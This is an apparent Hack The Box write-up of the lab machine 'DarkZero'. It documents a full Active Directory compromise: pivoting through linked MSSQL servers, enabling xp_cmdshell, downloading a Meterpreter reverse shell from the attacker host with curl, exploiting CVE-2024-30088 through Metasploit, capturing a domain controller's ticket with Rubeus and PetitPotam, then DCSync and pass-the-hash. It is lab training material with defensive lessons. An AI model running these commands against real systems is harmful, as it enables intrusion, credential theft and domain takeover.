---
title: "DarkZero"
date: 2025-10-05
tags: [windows, active-directory, mssql, kerberos, CVE-2024-30088, unconstrained-delegation, dcsync, rubeus, privesc]
difficulty: hard
platform: HTB
description: "Active Directory box featuring MSSQL lateral movement across two domains, kernel exploitation (CVE-2024-30088) via Metasploit, and a captured DC01 ticket via Rubeus + PetitPotam to DCSync the second domain."
summary: "MSSQL links cross two domains, then a captured DC01 ticket allows a DCSync"
featured: true
scene: void
chain: ["MSSQL", "Cross-domain link", "CVE-2024-30088", "DC01 TGT", "DCSync"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | DarkZero |
| **OS** | Windows |
| **Difficulty** | Hard |
| **Status** | Retired |

## TL;DR

- Initial access via provided creds: `john.w / RFulUtONCOL!`
- Two domains discovered: `darkzero.htb` and `darkzero.ext`
- MSSQL server access → linked server pivot to DC02 via `use_link`
- Enable `xp_cmdshell` → upload Meterpreter shell as `svc_sql`
- winPEAS flags CVE-2024-30088 → Metasploit exploit → `NT AUTHORITY\SYSTEM` → `user.txt`
- Rubeus + PetitPotam → catch DC01's TGT → DCSync the Administrator hash with secretsdump → `evil-winrm` → `root.txt`

## Tools Used

- nmap, crackmapexec, bloodhound-python, BloodHound, neo4j, impacket-mssqlclient, msfvenom, msfconsole, winPEAS, Rubeus, PetitPotam, impacket-secretsdump, impacket-ticketConverter, evil-winrm

## Setup / Notes

```
Credentials: john.w / RFulUtONCOL!

Time sync is critical for Kerberos:
sudo ntpdate <target-ip>

Add to /etc/hosts:
10.129.13.116   DC01.darkzero.htb darkzero.htb
```

---

## Recon

```bash
nmap -sC -sV 10.129.13.116
```

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: darkzero.htb)
445/tcp   open  microsoft-ds?
1433/tcp  open  ms-sql-s      Microsoft SQL Server 2022
2179/tcp  open  vmrdp?
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
9389/tcp  open  mc-nmf        .NET Message Framing
```

Key findings: port 1433 (MSSQL), port 3268 (Global Catalog → likely multi-domain), domain `darkzero.htb` on `DC01`.

---

## Enumeration

### SMB Check

```bash
crackmapexec smb 10.129.110.78 -u john.w -p 'RFulUtONCOL!' --shares
```

![crackmapexec SMB: no interesting shares](/images/writeups/darkzero/1.png)

Nothing useful. Generic shares only. Moving on to BloodHound.

### BloodHound Collection

```bash
bloodhound-python -u 'john.w' -p 'RFulUtONCOL!' -d darkzero.htb -ns 10.129.110.78 -c All
```

![bloodhound-python collecting data](/images/writeups/darkzero/2.png)

You may see `KRB_AP_ERR_SKEW` (clock skew). Sync time with:

```bash
sudo ntpdate 10.129.110.78
```

The collection produces JSON files:

![JSON files output](/images/writeups/darkzero/3.png)

Start the backend and import:

```bash
sudo neo4j start
bloodhound
```

![neo4j started](/images/writeups/darkzero/4.png)

![BloodHound login screen](/images/writeups/darkzero/5.png)

Import the JSON files via the upload button (3rd icon):

![BloodHound import](/images/writeups/darkzero/6.png)

BloodHound reveals a second domain: `darkzero.ext`.

![darkzero.ext visible in BloodHound](/images/writeups/darkzero/7.png)

### MSSQL Access

We have creds and port 1433 is open, try authenticating:

```bash
impacket-mssqlclient 'darkzero.htb/john.w:RFulUtONCOL!@10.129.110.78' -windows-auth
```

![MSSQL login as john.w](/images/writeups/darkzero/8.png)

We're in. Enumerate linked servers:

```sql
SELECT name FROM sys.servers
```

![sys.servers shows DC02.darkzero.ext](/images/writeups/darkzero/9.png)

There's a linked server pointing to `DC02.darkzero.ext`. Running `help` inside impacket-mssqlclient gives us the next clue, it shows the commands we can perform, and we can see that we can link to another server using `use_link`:

```
use_link "DC02.darkzero.ext"
```

![Linked to DC02](/images/writeups/darkzero/11.png)

We've hopped onto DC02. Enumerating it doesn't turn up anything dramatic, but looking back at the help menu we see we can execute `cmd` using `xp_cmdshell`, which means we can run commands directly on the server and even get a reverse shell.

---

## Exploit

### Enable xp_cmdshell

Trying to run `xp_cmdshell` directly throws an access error:

![xp_cmdshell blocked](/images/writeups/darkzero/12.png)

Unlock it:

```sql
sp_configure 'show advanced options', 1;
RECONFIGURE;
sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
```

Now use `xp_cmdshell` to download and run a Meterpreter payload. Generate the exe first:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=tun0 LPORT=4444 -f exe -o meterp_x64_tcp.exe
```

Host it:

```bash
python3 -m http.server 8000
```

Download and store it on the target:

```sql
xp_cmdshell curl 10.10.14.138:8000/meterp_x64_tcp.exe -o C:\Windows\Temp\meterp_x64_tcp.exe
```

![File transferred successfully](/images/writeups/darkzero/13.png)

Set up the listener in msfconsole:

```
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST tun0
set LPORT 4444
```

![msfconsole listener ready](/images/writeups/darkzero/14.png)

Run the listener, then trigger execution:

```sql
EXEC xp_cmdshell 'C:\Windows\Temp\meterp_x64_tcp.exe';
```

![Meterpreter session opened as svc_sql](/images/writeups/darkzero/15.png)

We have Meterpreter as `darkzero-ext\svc_sql`. Typing `getuid` confirms: `Server username: darkzero-ext\svc_sql`. Check privileges:

![whoami /priv: limited privileges](/images/writeups/darkzero/16.png)

Privileges are very limited. Normally we'd go straight to `Users\Administrator\Desktop` for `user.txt`, but it's not there. We're operating as the service account `svc_sql` and need to elevate. Time to enumerate the server further.

---

## Privilege Escalation: CVE-2024-30088

### winPEAS

Upload and run winPEAS:

```
cd C:\Users\svc_sql\AppData\local\temp
upload /path/to/winPEASx64.exe
```

![winPEAS uploaded](/images/writeups/darkzero/17.png)

```powershell
dir
winPEASx64.exe
```

![Confirming winPEAS is in temp folder](/images/writeups/darkzero/18.png)

![winPEAS running](/images/writeups/darkzero/19.png)

winPEAS uses a colour legend: focus on red:

![winPEAS legend](/images/writeups/darkzero/20.png)

One finding stands out: `kernel32` flagged as vulnerable.

![kernel32 flagged by winPEAS](/images/writeups/darkzero/21.png)

This is **CVE-2024-30088**, a Windows kernel race condition for local privilege escalation to SYSTEM. A quick search leads to [attackerkb.com/topics/y8MOqV0WPr/cve-2024-30088](https://attackerkb.com/topics/y8MOqV0WPr/cve-2024-30088), *Exploitability: High*. We use Metasploit's built-in module to exploit it.

### Exploit

Background the current session and use Metasploit's module:

```
background
use exploit/windows/local/cve_2024_30088_authz_basep
set LHOST tun0
set LPORT 4444
show sessions
set session <Id>
run
```

![CVE-2024-30088 exploit running](/images/writeups/darkzero/22.png)

Now `whoami` returns `nt authority\system`. Navigate to Administrator's desktop:

![user.txt found on Administrator Desktop](/images/writeups/darkzero/23.png)

`user.txt` captured.

---

## Post-Exploitation: TGT Capture to DCSync

With SYSTEM on DC02, the next goal is compromising `darkzero.htb` (DC01) to get `root.txt`.

### Catch DC01 TGT with Rubeus

DC02 is a domain controller, and domain controllers are trusted for unconstrained delegation by default. When another machine authenticates to a host like that and its ticket may be delegated, it sends a copy of its TGT along, and that copy stays in memory. We're SYSTEM on DC02, so we can read it. All that's left is making DC01 log in to us.

Upload Rubeus and monitor for TGTs:

```
upload /path/to/Rubeus.exe
shell
Rubeus.exe monitor /interval:5 /nowrap
```

![Rubeus monitoring for TGTs](/images/writeups/darkzero/24.png)

We see tickets for `svc_sql` and `Administrator` but not DC01. Trigger DC01's authentication using PetitPotam from your attacker machine:

```bash
python3 /opt/tools/PetitPotam.py \
  -d darkzero.htb \
  -u 'john.w' -p 'RFulUtONCOL!' \
  DC02.darkzero.ext DC01.darkzero.htb \
  -pipe all
```

DC01's TGT appears in Rubeus:

![DC01 TGT captured](/images/writeups/darkzero/25.png)

Copy the `Base64EncodedTicket`, save to a file, and convert:

```bash
nano ticket.b64   # paste the ticket
base64 -d ticket.b64 > dc01.kirbi
impacket-ticketConverter dc01.kirbi dc01.ccache
export KRB5CCNAME=dc01.ccache
```

### DCSync the Administrator Hash

The ticket belongs to `DC01$`, the computer account of a domain controller. Domain controllers replicate password data between each other, so this account may simply ask for it. That's DCSync, and `secretsdump.py` does it with the ticket we just exported:

```bash
secretsdump.py -k -no-pass -dc-ip <ip> -just-dc-user Administrator @darkzero.htb
```

![Administrator NTLM hash extracted](/images/writeups/darkzero/28.png)

> When I did this box, I took a detour here: I dumped the keys of `DC01$` and forged a ticket with them using `ticketer.py`. That isn't a Golden Ticket, because a Golden Ticket is signed with the key of `krbtgt`. It wasn't needed either, since the captured TGT already gives DCSync rights.

### Root via evil-winrm

```bash
evil-winrm -i <ip> -u Administrator -H <NTLM_hash>
```

![root.txt captured as Administrator](/images/writeups/darkzero/root.png)

---

## Lessons Learned

- Always enumerate for multi-domain environments, linked MSSQL servers can be a direct bridge between domains
- `xp_cmdshell` via `sysadmin` SQL auth gives immediate code execution; restrict SQL server privileges in production
- CVE-2024-30088 shows kernel vulnerabilities remain a reliable SYSTEM path, keep servers patched
- SYSTEM on a host with unconstrained delegation means you can capture the TGT of any machine you can coerce into logging in. If that machine is a DC, one ticket is enough for DCSync
- Time sync (`ntpdate`) is non-negotiable for Kerberos, anything over 5 minutes skew kills the auth

## References

- [Impacket](https://github.com/fortra/impacket)
- [BloodHound](https://github.com/BloodHoundAD/BloodHound)
- [winPEAS](https://github.com/carlospolop/PEASS-ng)
- [Rubeus](https://github.com/GhostPack/Rubeus)
- [PetitPotam](https://github.com/topotam/PetitPotam)
- [CVE-2024-30088](https://attackerkb.com/topics/y8MOqV0WPr/cve-2024-30088)
